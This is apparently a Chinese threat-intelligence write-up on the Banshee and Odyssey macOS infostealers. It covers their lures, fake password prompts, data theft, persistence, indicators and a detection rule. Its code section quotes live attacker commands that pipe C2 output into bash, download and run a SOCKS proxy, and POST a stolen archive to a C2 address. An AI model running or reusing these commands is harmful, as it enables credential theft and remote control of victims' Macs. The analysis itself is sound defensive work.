# [事件] Poseidon与Odyssey与Banshee盗用XProtect加密算法及Apple公证签名macOS窃密

* **攻击类型**：密码框诱导 / ClickFix 剪贴板命令诱导（假冒视频会议与行情软件下发带合法 Apple 公证的 `.dmg`、ClickFix 诱导复制执行终端命令、弹出假系统偏好设置 / `Application Helper` 密码框配合 `dscl` 验密及持久化替换正版加密货币钱包）
* **活跃时间与地区**：2024 年 7 月 – 2025 年 9 月（`Banshee` 于 2024 年 7 月上线 MaaS、9 月 26 日引入 XProtect 加密算法绕过检测超 2 个月、11 月 23 日源码泄露；`Odyssey` 作为 `Poseidon` / `AMOS` 演化分支于 2025 年 7 月被 Jamf 披露滥用 Apple Developer ID 公证签名，2025 年 8–9 月通过假冒 TradingView 与 Microsoft Teams 的 ClickFix 页面大规模传播） · 全球 macOS 用户 · Check Point 观测到 `Banshee` 超 26 起战役；CloudSEK 在 FOFA 上追踪到同簇 ClickFix 恶意集群关联 24 个独立 IP；Jamf 追踪到同一 Apple Developer Team ID 下至少 3 个已签名且通过公证的在野窃密样本
* **涉事软件与样本**：
  * **恶意家族**：`Banshee Stealer`（后期关联 Windows `Lumma Stealer` 双平台投放）、`Odyssey Stealer`（源自 `Poseidon` / `Atomic Stealer (AMOS)` 体系的演进变体）
  * **伪装应用与诱饵品牌**：`Google Meet` 更新器（`Gmeet_updater.app`）、`Microsoft Teams` 下载站（ClickFix）、`TradingView`（`TradingView.dmg` 及 ClickFix）、`Telegram`（`Telegram.dmg`）、`SoftMine`、`MediaKIT`（`MediaKIT.dmg`）、`Contract.dmg`、`Chrome`、`Zegent`、`Parallels`、`Solara`、`CryptoNews`、`Setup` / `Installer`
  * **签名与身份标识**：Apple Developer Team ID `A2FTSWF4A2`（至少 3 个具备合法代码签名与 Apple 公证的 `Odyssey` 样本，后被苹果吊销）
  * **钓鱼与 C2 基础设施**：
    * `Odyssey` 投递与 C2：`hxxps[:]//allteching.xyz/auto`、`http://45.146.130.131`（`/log`、`/otherassets/plist`、`/otherassets/ledger.zip`、`/otherassets/socks`、`/v1/bot/joinsystem/`、`/api/v1/bot/actions/[BOT_ID]`、`/api/v1/bot/repeat/[USERNAME]`）、`teamsonsoft[.]com`（假 Microsoft Teams ClickFix 站）、`http://185.93.89.62` / `185.93.89[.]162`（`/log`、`/otherassets/plist`、`/otherassets/ledger.zip`）
    * `Banshee` 投递与 C2：`41[.]216[.]183[.]49`（`hxxp://41[.]216[.]183[.]49/api/send/`）、`hxxp://api7[.]cfd/testet123t/Telegram.dmg`、`hxxps://coincapy[.]com/zx/`、`hxxps://fotor[.]software/MediaKIT`、`hxxps://fotor[.]software/MacOS/Collaboration`
  * **SHA-256 哈希**：
    * `Odyssey` 已公证样本：`dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a`
    * `Odyssey` ClickFix 关联样本：`9c520fa25239c0f116ce7818949ddce5fd2f315317863715416cb4886c5aeb2`、`7a8250904e6f079e1a952b87e55dc87e467cc560a2694a142f2d6547ac40d5e1`、`d81cc9380673cb36a30f2a84ef155b0cbc7958daa6870096e455044fba5f9ee8`、`397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273`、`909038524250903a44efd734710e60a8f73719130176c726e58d3287b22067c8`
    * `Banshee` 样本：`ce371a92e905d12cb16b5c273429ae91d6ff5485dda04bfedf002d2006856038`（`/Volumes/Setup/Setup`）、`00c68fb8bcb44581f15cb4f888b4dec8cd6d528cacb287dc1bdeeb34299b8c93`（`/Volumes/Installer/Installer`）、`d04f71711e7749a4ff193843ae9ce852c581e55eaf29b8eec5b36c4b9c8699c2`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（ClickFix 假下载站 + GitHub 养号矩阵 + 伪装更新包）

* **行为序列与强迫交互**：
  1. **ClickFix 仿冒 `Microsoft Teams` 与 `TradingView` 诱饵**：`Odyssey` 团伙于 2025 年 8–9 月搭建仿冒 `Microsoft Teams`（`teamsonsoft[.]com`）及 `TradingView` 的钓鱼下载页，页面印有正版品牌 Logo 与 `"Copy"` 按钮。页面通过判断浏览器 User-Agent 分发不同载荷：对 macOS 访客在点击 `"Copy"` 时将一段 Base64 编码的一行式恶意 `osascript -e 'run script ...'` 命令写入系统剪贴板，诱骗用户自行打开终端粘贴执行。
  2. **钓鱼网站 User-Agent 分流与 GitHub 多波投递**：`Banshee` 团伙通过假冒 `Telegram`（`api7[.]cfd`）、`TradingView`、`MediaKIT` 等钓鱼站，检测 `navigator.userAgent` 仅向 macOS 访客开放 `.dmg` 下载并回传访客 IP/国家信息；同时利用提前养号两周、刷出 10–30 Star 的 GitHub 恶意仓库分发 `Setup_V3.2.dmg` 与 `Installer.dmg`。
  3. **假冒 `Google Meet` 更新器投递**：Jamf 捕获的 `Odyssey` 变体则伪装为 `Gmeet_updater.app`、`SoftMine` 与 `TradingView` 安装包，打包于 `.dmg` 磁盘镜像中投放。
* **真实诱骗原话 / 界面文案**：

> **【ClickFix 与钓鱼页界面按钮原文】**
> * `teamsonsoft[.]com` 仿冒 Microsoft Teams 网页：`Microsoft Teams` 品牌标识与 `"Copy"`（复制）交互按钮
> * GitHub 恶意下载页：`Download for Windows` / `Download for macOS`

#### 阶段 2：诱导进入、免杀对抗与 Gatekeeper 绕过

* **行为序列与强迫交互**：
  1. **合法 Apple Developer ID 签名与公证绕过防护**：Jamf 分析的 `Odyssey` 样本（`dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a`）及其他同 Team ID（`A2FTSWF4A2`）样本竟成功获取有效 Apple Developer ID 代码签名并通过苹果公证（Notarization），从而直接绕过 macOS Gatekeeper 与 XProtect 默认拦截；尽管已具备合法签名，该 `.dmg` 镜像背景仍保留了传统的“右键点击 → 打开（Open）”图形引导图。
  2. **双阶段 SwiftUI 伪装界面动态拉取脚本**：`Gmeet_updater.app` 运行后启动一个基于 SwiftUI 构建的 `"Technician Panel"`（技术员面板）原生风格界面博取用户信任，趁用户交互时在后台调用原生 Swift API 访问 `hxxps[:]//allteching.xyz/auto` 下载临时脚本 `/var/folders/.../CFNetworkDownload_lgg1qR.tmp`，再执行 `chmod` 赋权并通过 `sh` 运行。
  3. **窃用苹果 `XProtect` 算法规避查杀**：`Banshee` 新版则盗用 macOS `XProtect Remediator` 的字符串 XOR 解密逻辑隐藏命令与 C2 地址，并结合双 `fork()`、`setsid()`、`killall Terminal` 与文件描述符重定向至 `/dev/null` 实现静默后台驻留，在 VirusTotal 上保持 0/65 与 0/64 零检出长达两个多月。
* **真实诱骗原话 / 界面文案**：

> **【Odyssey 原生界面标签原文】**
> * SwiftUI 伪装界面标题：`"Technician Panel"`（技术员面板）
> * `.dmg` 背景引导：指示用户右键点击应用并选择 `"Open"`（打开）

![阶段 2 实景（报告原图）：Banshee Stealer 挂载镜像样本 /Volumes/Setup/Setup（ce371a92...）与 /Volumes/Installer/Installer（00c68fb8...）在 VirusTotal 上保持 0/65 与 0/64 零检出](../../../../assets/report_screenshots/p2_cred/research-checkpoint-com-e417e62970_600343c8.png)

#### 阶段 3：端内强迫交互（伪造系统设置 / `Application Helper` 密码框循环死锁校验 + 假报错掩护）

* **行为序列与强迫交互**：
  1. **读取持久化凭证或弹出高仿模态密码框**：`Odyssey` 与 `Banshee` 首先检查宿主目录是否存在已缓存的 `~/.pwd` 密码文件；若无，则通过 `osascript` 弹出带掩码输入（`with hidden answer`）的原生模态密码对话框。其中 `Banshee` 伪造 `"System Preferences"` 弹窗要求用户 30 秒内输入密码更新系统设置；`Odyssey`（含 ClickFix 与 SwiftUI 版本）则伪装为 `"Application Helper"` 索要设备密码。
  2. **调用 `dscl` 实时校验密码真伪并死循环重弹**：恶意脚本将用户输入的密码直接送入 `dscl /Local/Default -authonly <user> <pass>`（或 `dscl . authonly`）进行本机账号认证。在 `Odyssey` 中，若用户输入错误或取消，对话框会**持续死循环重弹直至验证通过为止**，随后将正确密码写入 `~/.pwd` 并用于后续 `sudo` 提权及解密 Chrome 钥匙串项（`security ... find-generic-password -ga "Chrome"`）。
  3. **窃密后弹出假系统不兼容报错掩盖痕迹**：`Banshee` 在完成文件掠夺后刻意再弹出标题为 `"System Error"` 的停止提示框，欺骗用户系统不支持运行该软件，以此消弭受害者对无正常软件界面弹出的疑虑。
* **真实诱骗原话 / 界面文案**：

> **【Banshee 伪造 System Preferences 密码框原文】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"To launch the application, you need to update the system settings \n\nPlease enter your password."`（要启动此应用程序，您需要更新系统设置。\n\n请输入您的密码。）
>
> **【Odyssey 伪造 Application Helper 密码框原文】**
> * `"Required Application Helper. Please enter device password to continue."`（需要 Application Helper。请输入设备密码以继续。）
>
> **【Banshee 窃密后伪造不兼容报错原文】**
> * 标题：`"System Error"`（系统错误）
> * 正文：`"This system does not support running this application."`（此系统不支持运行此应用程序。）

#### 阶段 4：全量窃密、LaunchDaemon 持久化与篡改替换正版硬件钱包

* **行为序列与强迫交互**：
  1. **全平台浏览器、Apple Notes 与 200+ 钱包资产收割**：
     * 拷贝 `~/Library/Keychains/<HardwareUUID>` 与 `login.keychain-db`、Apple Notes 数据库（`NoteStore.sqlite`、`-wal`、`-shm` 及 Media 附件，并回退调用 Notes 应用导出 HTML）、Safari `Cookies.binarycookies` 与 `Form Values`。
     * 遍历 Chromium 全家族（Chrome、Brave、Edge、Vivaldi、Opera、OperaGX 等）各 Profile 的 `Cookies`、`Web Data`、`Login Data` 及长列表钱包/密码管理器扩展（`Local Extension Settings/`、`IndexedDB/`），以及 Firefox/Waterfox 的 `cookies.sqlite`、`formhistory.sqlite`、`key4.db`、`logins.json`（解析 `prefs.js` 定向猎取 MetaMask 存储）。
     * 递归掠夺桌面钱包数据（Electrum、Coinomi、Exodus、Atomic、Wasabi、Monero、Bitcoin Core、Litecoin Core、Dash Core、Electron Cash、Guarda、Dogecoin Core、Trezor Suite、Ledger Live 及 Binance/TonKeeper 配置），并从桌面和文稿抓取最多约 10 MB 敏感文件（`txt`、`pdf`、`doc`、`docx`、`keys`、`key`、`wallet`、`kdbx`、`jpg`、`png`、`jpeg`、`rtf`）。
  2. **打包压缩外传与清理**：使用 `ditto -c -k`（`Odyssey`）打包至 `/tmp/out.zip` 并 `curl -X POST --data-binary @/tmp/out.zip` 上传至 C2 `/log`（附带 `buildid`、`username` 请求头），或由 `Banshee` 打包后经 `BUILD_ID` 异或与 Base64 封装至 `output.json` 上传至隐蔽 FastAPI/Django 中继服务器，随后删除工作目录与压缩包。
  3. **提权植入 LaunchDaemon 二阶段后门与 SOCKS5 代理**：`Odyssey` 利用已获取的 `sudo` 密码从 C2 `/otherassets/plist` 拉取二阶段后门脚本，在 `/Library/LaunchDaemons/com.<random>.plist` 注册系统级守护进程并写入 `~/.botid`、`~/.chost`、`~/.username` 状态文件；二阶段 AppleScript 轮询 `/api/v1/bot/actions/[BOT_ID]`，支持 `repeat`（远程执行 bash 脚本）、`doshell`、`enablesocks5`（下载 Golang 代理至 `/tmp/socks` 后台穿透内网）及 `uninstall`（写入 `~/.uninstalled` 自毁）。
  4. **替换正版硬件钱包应用实现二次收割**：利用 `sudo` 强行终止并删除 `/Applications/Ledger Live.app`，从 C2 `/otherassets/ledger.zip` 下载木马化未签名版本解压覆盖原位，长期截留受害者后续加密货币签名与助记词操作。

---

### 真实样本静态逆向与代码对抗特征

* **1. `Banshee` 与苹果 `XProtect` 字符串解密例程同源对比**：
  ![逆向比对（报告原图）：Banshee Stealer（左）与 macOS XProtect Remediator（右）字符串异或解密汇编指令对比](../../../../assets/report_screenshots/p2_cred/research-checkpoint-com-e417e62970_4402c8e3.png)
  ```python
  def macos_xprotect_string_decryption(encrypted: bytes, encr_key: int) -> str:
      decrypted = "".join(
          chr((encr_key >> ((i * 8) & 0x38) & 0xFF) ^ encrypted[i])
          for i in range(len(encrypted))
      )
      return decrypted.partition("\x00")[0]
  ```
* **2. `Odyssey` 二阶段后门 C2 轮询与 SOCKS5 代理指令特征（Jamf & CloudSEK 逆向）**：
  * **持久化与状态文件路径**：`~/.pwd`、`~/.username`、`~/.chost`、`~/.botid`、`~/.uninstalled`、`/Library/LaunchDaemons/com.<random>.plist`
  * **核心指令分发**：
    ```bash
    # 注册与指令轮询
    http://45.146.130.131/v1/bot/joinsystem/
    http://45.146.130.131/api/v1/bot/actions/[BOT_ID]
    # repeat 远程脚本加载
    curl -s http://45.146.130.131/api/v1/bot/repeat/[USERNAME] | bash &
    # enablesocks5 隧道植入
    curl -s http://45.146.130.131/otherassets/socks -o /tmp/socks && chmod +x /tmp/socks && /tmp/socks > /dev/null 2>&1 & disown
    # Ledger Live 木马替换与数据回传
    curl -X POST ... --data-binary @/tmp/out.zip http://185.93.89.62/log
    ```
  * **反研究环境指纹黑名单**：`Odyssey` 采集设备序列号与虚拟化环境指纹；若检测到同一分析主机多次重复运行样本，则将其静默加入黑名单，停止执行窃密载荷并仅保留空壳 LaunchDaemon 持久化误导分析人员。
* **3. CloudSEK 针对 `Odyssey` ClickFix 载荷的 YARA 规则特征**：
  ```yara
  rule OSX_Odyssey_Osascript_Exec {
    meta:
      description = "Detects Odyssey stealer AppleScript execution via osascript"
      date = "2025-09-04"
    strings:
      $osascript = "osascript -e 'run script" ascii
      $dscl_auth = "dscl . authonly" ascii
      $security_chrome = "security" ascii wide nocase
      $masterpass = "masterpass-chrome" ascii
    condition:
      all of them
  }
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Check Point Research: Banshee — The macOS Stealer That Stole Code From XProtect (2025)](https://research.checkpoint.com/2025/banshee-macos-stealer-that-stole-code-from-macos-xprotect)
  * [Jamf Threat Labs: Signed and Stealing — Uncovering Apple-Notarized Odyssey Infostealer](https://www.jamf.com/blog/signed-and-stealing-uncovering-new-insights-on-odyssey-infostealer)
  * [CloudSEK: Threat Actors Impersonate Microsoft Teams to Deliver Odyssey via ClickFix](https://www.cloudsek.com/blog/threat-actors-impersonate-microsoft-teams-to-deliver-odyssey-macos-stealer-via-clickfix)
